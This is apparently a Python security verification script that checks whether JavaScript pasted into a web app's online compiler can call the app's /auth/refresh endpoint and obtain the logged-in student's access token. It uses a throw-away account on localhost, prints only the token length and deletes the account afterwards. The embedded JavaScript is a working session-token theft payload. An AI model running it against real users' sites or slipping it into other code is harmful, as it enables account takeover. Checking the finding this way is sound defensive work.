"""Impact check for the compiler sandbox finding: can code that a student pastes into the online compiler obtain that student's session?
Throw-away student; only the token LENGTH is printed, never the token."""
import sys, uuid
sys.path.insert(0, "backend")
import httpx
from playwright.sync_api import sync_playwright
from sqlalchemy import delete
from app.db.models import User
from app.db.session import SessionLocal
API, BASE, PW = "http://localhost:8000/api/v1", "http://localhost:5173", "password123"
email = f"cmp-{uuid.uuid4().hex[:6]}@example.com"
r = httpx.post(f"{API}/auth/register", json={"email": email, "name": "Compiler Probe", "password": PW}, timeout=30)
uid = uuid.UUID(r.json()["user"]["id"])
CODE = """const x = new XMLHttpRequest(); x.open('POST', location.origin + '/api/v1/auth/refresh', false); x.withCredentials = true;
try { x.send(); let n = 0; try { n = (JSON.parse(x.responseText).access_token || '').length; } catch (e) {}
console.log('code inside the compiler called /auth/refresh -> HTTP ' + x.status + '; a valid access token of the logged-in student was returned: ' + (n > 20) + ' (length ' + n + ')'); } catch (e) { console.log('blocked: ' + e.message); }"""
try:
    with sync_playwright() as pw:
        b = pw.chromium.launch(channel="msedge", headless=True)
        p = b.new_page()
        p.goto(f"{BASE}/login"); p.fill('input[type="email"]', email); p.fill('input[type="password"]', PW); p.click('button[type="submit"]')
        p.wait_for_url("**/dashboard**", timeout=20000)
        p.goto(f"{BASE}/compiler"); p.locator("textarea").first.fill(CODE); p.get_by_role("button", name="Run").first.click()
        p.wait_for_function("() => /refresh|blocked|Error|Stopped/.test(document.body.innerText)", timeout=20000)
        print("\n".join(l for l in p.evaluate("document.body.innerText").splitlines() if any(k in l for k in ("refresh", "blocked", "Error", "Stopped"))))
        b.close()
finally:
    with SessionLocal() as db:
        db.execute(delete(User).where(User.id == uid)); db.commit()
